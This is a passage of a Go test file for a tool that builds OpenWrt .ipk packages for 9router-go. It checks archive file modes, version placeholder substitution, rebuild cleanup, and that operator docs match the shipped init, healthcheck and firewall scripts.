		if !bytes.Equal(after, before[name]) {
			t.Errorf("%s changed after a failed index write (%d bytes now, %d before): "+
				"a half-replaced pair is a feed that has an update opkg cannot see",
				name, len(after), len(before))
		}
		if strings.Contains(string(after), "1.9.15") {
			t.Errorf("%s carries the newer version the failed write was staging:\n%s",
				name, after)
		}
	}
	// No staged half of the pair may survive: a leftover .tmp beside a feed is
	// what makes the next reader wonder which file is the index.
	for _, name := range []string{"Packages.tmp", "Packages.gz.tmp"} {
		if _, err := os.Stat(filepath.Join(dir, name)); err == nil {
			t.Errorf("%s survived the failed write", name)
		}
	}
}

// untarGzWithHeaders reads a gzipped tar and returns every regular file's
// header, keyed by its package-relative name. untarGz drops the headers, so
// the mode bits — the difference between a script the router can exec and one
// it cannot — were unreadable from a test until this helper existed.
func untarGzWithHeaders(t *testing.T, blob []byte) map[string]tar.Header {
	t.Helper()
	zr, err := gzip.NewReader(bytes.NewReader(blob))
	if err != nil {
		t.Fatalf("open gzip member: %v", err)
	}
	tr := tar.NewReader(zr)
	out := make(map[string]tar.Header)
	for {
		h, err := tr.Next()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			t.Fatalf("read tar: %v", err)
		}
		if h.Typeflag != tar.TypeReg {
			continue
		}
		out[strings.TrimPrefix(h.Name, "./")] = *h
	}
	return out
}

// TestIpkMemberModes is the mode table AGENTS.md §6 promises: the init script
// and the helpers ship 0755, the config, the keep.d drop-in, the Lua tree and
// the ACL ship 0644. TestIpkArchiveLayout checks member presence only, so
// flipping the init script to 0644 shipped unexecuted with every test green —
// the package installs, the service never starts, and nothing says why. The
// message names the member and both modes, because the fix is one line in the
// mode table in loadAssets.
// copyTree replicates a directory tree, preserving file modes, so a test can
// stage packaging assets it may safely modify.
func copyTree(src, dst string) error {
	return filepath.Walk(src, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		rel, err := filepath.Rel(src, path)
		if err != nil {
			return err
		}
		target := filepath.Join(dst, rel)
		if info.IsDir() {
			return os.MkdirAll(target, 0o755)
		}
		data, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		return os.WriteFile(target, data, info.Mode().Perm())
	})
}

// TestVersionPlaceholderIsSubstitutedInEveryControlMember pins the placeholder
// across both control archives and, one archive wider, across both data
// archives. withVersion used to cover the main package's postinst alone, so a
// prerm or the LuCI postinst that wanted the version would ship the literal
// token — and a leaked placeholder is what AGENTS.md's landmine table names,
// because nothing downstream fails on it. The packaging tree is copied to a
// temp dir and the placeholder is appended to both control scripts, which is
// the shape a future edit would produce; the table then reads every control
// and data member of both packages. The data half is the ratchet: withVersion
// is deliberately control-only, so a data member that ever names the
// placeholder (a helper script, a LuCI template) ships the token verbatim
// until the substitution is extended there.
func TestVersionPlaceholderIsSubstitutedInEveryControlMember(t *testing.T) {
	staged := t.TempDir()
	if err := copyTree(assetsDir(t), staged); err != nil {
		t.Fatalf("stage the packaging assets: %v", err)
	}
	for _, rel := range []string{"prerm", "luci-app-9router-go/postinst"} {
		path := filepath.Join(staged, filepath.FromSlash(rel))
		f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0)
		if err != nil {
			t.Fatalf("open %s for append: %v", rel, err)
		}
		if _, err := fmt.Fprintf(f, "\necho 'installed: @VERSION@'\n"); err != nil {
			t.Fatalf("append @VERSION@ to %s: %v", rel, err)
		}
		if err := f.Close(); err != nil {
			t.Fatalf("close %s: %v", rel, err)
		}
	}

	dist := t.TempDir()
	if err := run("1.9.14", dist, staged, "", targets(t)); err != nil {
		t.Fatalf("ipkbuild run: %v", err)
	}
	for _, c := range []struct{ ipk, pkg, versioned string }{
		{"9router-go_1.9.14_x86_64.ipk", "9router-go", "prerm"},
		{"luci-app-9router-go_1.9.14_all.ipk", "luci-app-9router-go", "postinst"},
	} {
		t.Run(c.pkg, func(t *testing.T) {
			blob, err := os.ReadFile(filepath.Join(dist, "x86_64", c.ipk))
			if err != nil {
				t.Fatalf("read %s: %v", c.ipk, err)
			}
			members, err := parseIpk(blob)
			if err != nil {
				t.Fatalf("parse %s: %v", c.ipk, err)
			}
			control := untarGz(t, members[1]["control.tar.gz"])
			if len(control) == 0 {
				t.Fatalf("%s ships no control.tar.gz members", c.ipk)
			}
			for name, body := range control {
				if bytes.Contains(body, []byte("@VERSION@")) {
					t.Errorf("%s's control member %s still carries the @VERSION@ placeholder", c.pkg, name)
				}
			}
			data := untarGz(t, members[2]["data.tar.gz"])
			if len(data) == 0 {
				t.Fatalf("%s ships no data.tar.gz members", c.ipk)
			}
			for name, body := range data {
				if bytes.Contains(body, []byte("@VERSION@")) {
					t.Errorf("%s's data member %s still carries the @VERSION@ placeholder", c.pkg, name)
				}
			}
			// The member the placeholder was appended to is also the one that
			// has to carry the substituted version, not an empty string.
			if versioned := string(control[c.versioned]); !strings.Contains(versioned, "1.9.14") {
				t.Errorf("%s's %s does not carry the package version:\n%s", c.pkg, c.versioned, versioned)
			}
		})
	}
}

func TestIpkMemberModes(t *testing.T) {
	dist := buildOnce(t)
	for _, c := range []struct {
		ipk      string
		archive  string
		member   string
		wantMode int64
	}{
		{"9router-go_1.9.14_x86_64.ipk", "control.tar.gz", "control", 0o644},
		{"9router-go_1.9.14_x86_64.ipk", "control.tar.gz", "postinst", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "control.tar.gz", "prerm", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "control.tar.gz", "conffiles", 0o644},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "usr/libexec/9router-go/9router-go", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "etc/init.d/9router-go", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "etc/config/9router-go", 0o644},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "lib/upgrade/keep.d/9router-go", 0o644},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "usr/bin/9router-go", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "usr/bin/9router-go-feed", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "usr/bin/9router-go-backup", 0o755},
		{"9router-go_1.9.14_x86_64.ipk", "data.tar.gz", "usr/bin/9router-go-healthcheck", 0o755},
		{"luci-app-9router-go_1.9.14_all.ipk", "control.tar.gz", "control", 0o644},
		{"luci-app-9router-go_1.9.14_all.ipk", "control.tar.gz", "postinst", 0o755},
		{"luci-app-9router-go_1.9.14_all.ipk", "data.tar.gz", "usr/lib/lua/luci/controller/9router-go.lua", 0o644},
		{"luci-app-9router-go_1.9.14_all.ipk", "data.tar.gz", "usr/lib/lua/luci/model/cbi/9router-go/main.lua", 0o644},
		{"luci-app-9router-go_1.9.14_all.ipk", "data.tar.gz", "usr/lib/lua/luci/view/9router-go/overview.htm", 0o644},
		{"luci-app-9router-go_1.9.14_all.ipk", "data.tar.gz", "usr/share/rpcd/acl.d/luci-app-9router-go.json", 0o644},
	} {
		name := c.ipk + " " + c.archive + " " + c.member
		t.Run(name, func(t *testing.T) {
			blob, err := os.ReadFile(filepath.Join(dist, "x86_64", c.ipk))
			if err != nil {
				t.Fatalf("read %s: %v", c.ipk, err)
			}
			members, err := parseIpk(blob)
			if err != nil {
				t.Fatalf("parse %s: %v", c.ipk, err)
			}
			var archive []byte
			for _, m := range members {
				if b, ok := m[c.archive]; ok {
					archive = b
					break
				}
			}
			if archive == nil {
				t.Fatalf("%s has no member %s", c.ipk, c.archive)
			}
			headers := untarGzWithHeaders(t, archive)
			h, ok := headers[c.member]
			if !ok {
				names := make([]string, 0, len(headers))
				for name := range headers {
					names = append(names, name)
				}
				t.Fatalf("%s has no member %s; has %v", c.archive, c.member, names)
			}
			if h.Mode != c.wantMode {
				t.Errorf("%s in %s ships mode %#o, want %#o: %s",
					c.member, c.archive, h.Mode, c.wantMode,
					modeConsequence(c.wantMode))
			}
		})
	}
}

// modeConsequence says what a wrong mode costs, so a failure line tells the
// reader why the bit matters rather than only what the number is.
func modeConsequence(want int64) string {
	if want == 0o755 {
		return "a script that is not executable never runs on the router"
	}
	return "a data file must not be executable or writable by others"
}

// TestWildcardHostsAreDocumentedAsProbedOnLoopback pins the doc against the
// probe the package actually ships. The doc promised an operator who set
// host='::' for dual-stack that the watchdog probes http://[::]:port/health,
// while the script's case maps ”|0.0.0.0|'::' to 127.0.0.1 — so the documented
// URL was the one thing the script never fetched, and 0.0.0.0 was not
// documented at all. Both spellings are asserted in the shell harness beside
// this; the doc half is what this test holds.
func TestWildcardHostsAreDocumentedAsProbedOnLoopback(t *testing.T) {
	docs, err := os.ReadFile(operatorDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", operatorDocPath, err)
	}
	body := string(docs)
	// The corrected sentence, which has to name the wildcard spellings and
	// say what the probe does with them.
	for _, want := range []string{
		"'0.0.0.0' and '::'",
		"probes loopback",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("%s does not carry %q, so a reader who sets a wildcard host is told nothing about it", operatorDocPath, want)
		}
	}
	// The old claim: '::' listed among the IPv6 literals the probe reaches
	// bracketed. Nothing else in the doc writes that list, so its presence is
	// the old sentence.
	if strings.Contains(body, "('::', '2001:db8::1')") {
		t.Errorf("%s still lists '::' among the IPv6 literals probed as http://[<host>]:<port>/health; the shipped probe rewrites it to 127.0.0.1", operatorDocPath)
	}
	// The bracketed URL must survive for the literals that really are probed
	// that way, so the rewording does not quietly delete the true half.
	if !strings.Contains(body, "http://[<host>]:<port>/health") {
		t.Errorf("%s no longer documents the bracketed URL a real IPv6 literal is probed with", operatorDocPath)
	}
}

// TestOpenLanZeroIsNotAClosedDoor pins the security wording in both files an
// operator reads. Three places claimed `open_lan=0` keeps LAN access closed,
// while the init script's rule only ever ADDS an ACCEPT rule: with the default
// host=” the listener binds every interface, so the dashboard is reachable
// wherever the lan zone accepts input — OpenWrt's default. An operator who
// reads "closed" leaves a default-password dashboard exposed on the LAN, which
// makes this a wording correction with a security consequence, not a nit.
//
// Both directions are asserted: the corrected sentence is present in each file,
// and the old claim is gone from each.
func TestOpenLanZeroIsNotAClosedDoor(t *testing.T) {
	for _, c := range []struct {
		path    string
		rel     string
		wantSub string
		oldSub  string
	}{
		{
			operatorDocPath,
			"../../docs/OPENWRT.md",
			"open_lan=0` writes no rule of its own — it does not close anything",
			"default 0: LAN access stays closed",
		},
		{
			filepath.Join("..", "..", "openwrt", "9router-go.config"),
			"../../openwrt/9router-go.config",
			"writes no rule of its own and does not close anything",
			"0 leaves LAN\n\t# access closed",
		},
	} {
		body, err := os.ReadFile(c.path)
		if err != nil {
			t.Fatalf("read %s: %v", c.rel, err)
		}
		text := string(body)
		if !strings.Contains(text, c.wantSub) {
			t.Errorf("%s does not say open_lan=0 closes nothing, so a reader still believes the default keeps the dashboard off the LAN", c.rel)
		}
		if strings.Contains(text, c.oldSub) {
			t.Errorf("%s still carries the old claim %q: the rule only adds an ACCEPT rule, so open_lan=0 opens nothing and closes nothing", c.rel, c.oldSub)
		}
	}
	// The switch that does keep the listener off the LAN has to be named in
	// both files, or the corrected sentence tells the reader what is wrong and
	// not what to set.
	for _, c := range []struct{ path, rel, want string }{
		{operatorDocPath, "../../docs/OPENWRT.md", "host=127.0.0.1"},
		{filepath.Join("..", "..", "openwrt", "9router-go.config"),
			"../../openwrt/9router-go.config", "host=127.0.0.1"},
	} {
		body, err := os.ReadFile(c.path)
		if err != nil {
			t.Fatalf("read %s: %v", c.rel, err)
		}
		if !strings.Contains(string(body), c.want) {
			t.Errorf("%s does not name %s as the switch that keeps the listener off the LAN", c.rel, c.want)

		}
	}
}

// TestHealthcheckZeroIsClampedNotDescribed pins the healthcheck doc against
// the clamps the shipped script applies. Both values are clamped before either
// comparison runs — `[ "$THRESHOLD" -lt 1 ] && THRESHOLD=3` and
// `[ "$TIMEOUT" -lt 1 ] && TIMEOUT=5` — so the paragraphs that explained a
// restart on every failed probe and a `wget -T 0` hang described restarts a
// stored 0 can no longer produce. An operator debugging restart churn was
// pointed at a removed mechanism.
//
// The ratchet holds both edges: the clamp sentence is present, and the old
// mechanism description is gone.
func TestHealthcheckZeroIsClampedNotDescribed(t *testing.T) {
	docs, err := os.ReadFile(operatorDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", operatorDocPath, err)
	}
	body := string(docs)
	for _, want := range []string{
		"is read as the shipped 3",
		"is read as the shipped 5",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("%s does not say a stored 0 (or an out-of-range value) %q: a reader is still told the stored 0 changes what the probe does", operatorDocPath, want)
		}
	}
	for _, old := range []string{
		"0 is not a threshold: the restart compare is `fails -ge threshold`",
		"0 is not a timeout: busybox wget reads a zero deadline",
	} {
		if strings.Contains(body, old) {
			t.Errorf("%s still describes the mechanism a stored 0 cannot reach: %q", operatorDocPath, old)
		}
	}
}

// TestRebuildIntoAnExistingOutLeavesOnlyTheNewest builds the same architecture
// twice into one output directory, which is what a local `make ipk` after a
// version bump does — `make ipk` never cleans dist/. The second build must
// leave the first build's .ipk files gone, not beside the new index:
// scripts/collect-ipk-assets.sh copies every *.ipk in the arch dir into the
// release, so a tree with a stale artifact ships two versions of both packages
// and an index describing one.
func TestRebuildIntoAnExistingOutLeavesOnlyTheNewest(t *testing.T) {
	dist := t.TempDir()
	for _, v := range []string{"1.9.14", "1.9.15"} {
		if err := run(v, dist, assetsDir(t), "", targets(t)); err != nil {
			t.Fatalf("ipkbuild run %s: %v", v, err)
		}
	}
	dir := filepath.Join(dist, "x86_64")
	var ipks []string
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatalf("read %s: %v", dir, err)
	}
	for _, e := range entries {
		if strings.HasSuffix(e.Name(), ".ipk") {
			ipks = append(ipks, e.Name())
		}
	}
	sort.Strings(ipks)
	want := []string{
		"9router-go_1.9.15_x86_64.ipk",
		"luci-app-9router-go_1.9.15_all.ipk",
	}
	if !slices.Equal(ipks, want) {
		t.Errorf("after two runs the arch dir holds %v, want only %v", ipks, want)
	}
	// The index has to describe the files that are actually there: a stale
	// .ipk beside a current index is the "feed disagrees with the artifacts"
	// state the manual forbids.
	raw, err := os.ReadFile(filepath.Join(dir, "Packages"))
	if err != nil {
		t.Fatalf("read Packages: %v", err)
	}
	for _, stale := range []string{"1.9.14", "_1.9.14_"} {
		if strings.Contains(string(raw), stale) {
			t.Errorf("the index still names the superseded build %q:\\n%s", stale, raw)
		}
	}
	for _, p := range want {
		if !strings.Contains(string(raw), p) {
			t.Errorf("the index does not name the shipped file %s:\\n%s", p, raw)
		}
	}
}

// TestDocumentedFirewallRuleMatchesTheScript pins the doc's rule against the
// options the init script actually writes. The doc listed `src`, `proto`,
// `dest_port` and `target` and omitted `enabled`, which the script sets on every
// rule: an operator inspecting /etc/config/firewall sees `option enabled '1'`,
// and someone hand-writing the rule from the doc omits it — a value that
// defaults to 0 on some releases, a rule that is silently disabled.
//
// The option names are read out of openwrt/9router-go.init rather than carried
// by the test, so an option added to firewall_allow_lan fails here until the doc
// names it. The duplicate-healing path is pinned too: `uci add` writes an
// anonymous section, the name option is the only stable handle, and every
// section carrying the name is repaired rather than duplicated.
func TestDocumentedFirewallRuleMatchesTheScript(t *testing.T) {
	script, err := os.ReadFile(filepath.Join("..", "..", "openwrt", "9router-go.init"))
	if err != nil {
		t.Fatalf("read the init script: %v", err)
	}
	docs, err := os.ReadFile(operatorDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", operatorDocPath, err)
	}
	docBody := string(docs)
	options := regexp.MustCompile(`(?m)firewall_set\s+"\$id"\s+([A-Za-z_]+)`).
		FindAllStringSubmatch(string(script), -1)
	if len(options) == 0 {
		t.Fatalf("no firewall_set calls in openwrt/9router-go.init: the LAN rule writes its options some other way now and this ratchet has to read that way")
	}
	seen := make(map[string]bool, len(options))
	for _, m := range options {
		if seen[m[1]] {
			continue
		}
		seen[m[1]] = true
		if !strings.Contains(docBody, m[1]+"=") {
			t.Errorf("%s documents the 9router-go-allow-lan rule without %s=, which the init script sets on every rule it owns: a hand-written rule that omits it is silently disabled", operatorDocPath, m[1])
		}
	}
	for _, want := range []string{
		"9router-go-allow-lan",
		"anonymous",
		"repaired in place rather than duplicated",
	} {
		if !strings.Contains(docBody, want) {
			t.Errorf("%s does not carry %q in the LAN firewall section: the rule's section is anonymous, matched by name, and every section carrying the name is repaired rather than duplicated", operatorDocPath, want)
		}
	}
}

// TestServiceControlHealthExampleNamesTheBoundHost pins the operator
// reference's service-control block to the listener the install actually has.
// The doc printed `wget -qO- http://127.0.0.1:20130/health` as a command that
// works as written, but the init script exports HOST only when the host option
// is non-empty (`procd_set_param env HOST="$host"` sits inside `if [ -n "$host" ]`),
// so any install that set host — the ones that set it precisely to keep the
// dashboard off the LAN, or bound to a single address for a reverse proxy — has
// no loopback listener and that exact command is refused.
//
// The service-control section is read on its own, so a string satisfied by
// prose elsewhere cannot stand in for the example. The pinned strings are the
// caveat ("only with the default host") and the bracketed IPv6 form
// (`http://[<host>]:<port>/health`, what busybox wget needs for an IPv6
// literal) the issue asks for.
func TestServiceControlHealthExampleNamesTheBoundHost(t *testing.T) {
	docs, err := os.ReadFile(operatorDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", operatorDocPath, err)
	}
	block := sectionAfter(t, string(docs), "## Service control")

	if !strings.Contains(block, "wget -qO- http://127.0.0.1:20130/health") {
		t.Fatalf("%s lost the service-control health one-liner", operatorDocPath)
	}
	// The caveat: the loopback URL is the default host's, not every install's.
	if !strings.Contains(block, "only with the default host") {
		t.Errorf("%s presents the loopback health URL without its caveat: with host set to anything else the listener is not on loopback and the command is refused", operatorDocPath)
	}
	// The bracketed IPv6 form, for the install that bound one.
	if !strings.Contains(block, "http://[<host>]:<port>/health") {
		t.Errorf("%s does not carry the bracketed IPv6 health URL; busybox wget cannot parse an unbracketed IPv6 literal", operatorDocPath)
	}
}

// sectionAfter returns the slice of body from the named heading up to the next
// heading of the same level, so a string pinned to one section cannot be
// satisfied by prose elsewhere in the file.
func sectionAfter(t *testing.T, body, heading string) string {
	t.Helper()
	at := strings.Index(body, heading)
	if at < 0 {
		t.Fatalf("no %q heading in the document", heading)
	}
	rest := body[at+len(heading):]
	if next := strings.Index(rest, "\n## "); next >= 0 {
		rest = rest[:next]
	}
	return rest
}

// TestRuntimeCopyIsReplacedOnAnyRecordedDifference pins the doc sentence that
// describes when the package binary is copied over the runtime copy. The
// operator reference says the copy is replaced "when the package is newer",
// but the shipped gate in openwrt/postinst compares inequality
// (`[ "$recorded" != "$PKG_VERSION" ]`), so a downgrade replaces it too: the
// recorded and package versions differing in either direction re-copies. The
// shell harness already asserts the real behaviour with
// `a differing recorded version replaces the runtime copy`; this holds the doc
// to it, and the "package always wins" half stays pinned so the sentence cannot
// be rewritten to only the new rule.
func TestRuntimeCopyIsReplacedOnAnyRecordedDifference(t *testing.T) {
	body, err := os.ReadFile(operatorDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", operatorDocPath, err)
	}
	text := string(body)
	if !strings.Contains(text, "whenever the recorded version differs") {
		t.Errorf("%s does not say the runtime copy is replaced whenever the recorded version differs; postinst compares inequality, so a downgrade replaces it too and the reader is told the opposite", operatorDocPath)
	}
	if strings.Contains(text, "when the package is newer") {
		t.Errorf("%s still says the copy is replaced when the package is newer; the shipped gate replaces it on any difference, including a downgrade", operatorDocPath)
	}
	if !strings.Contains(text, "package always wins") {
		t.Errorf("%s dropped the rule the sentence already carried ('the package always wins'); a device must not be left running a build opkg did not install", operatorDocPath)
	}
}
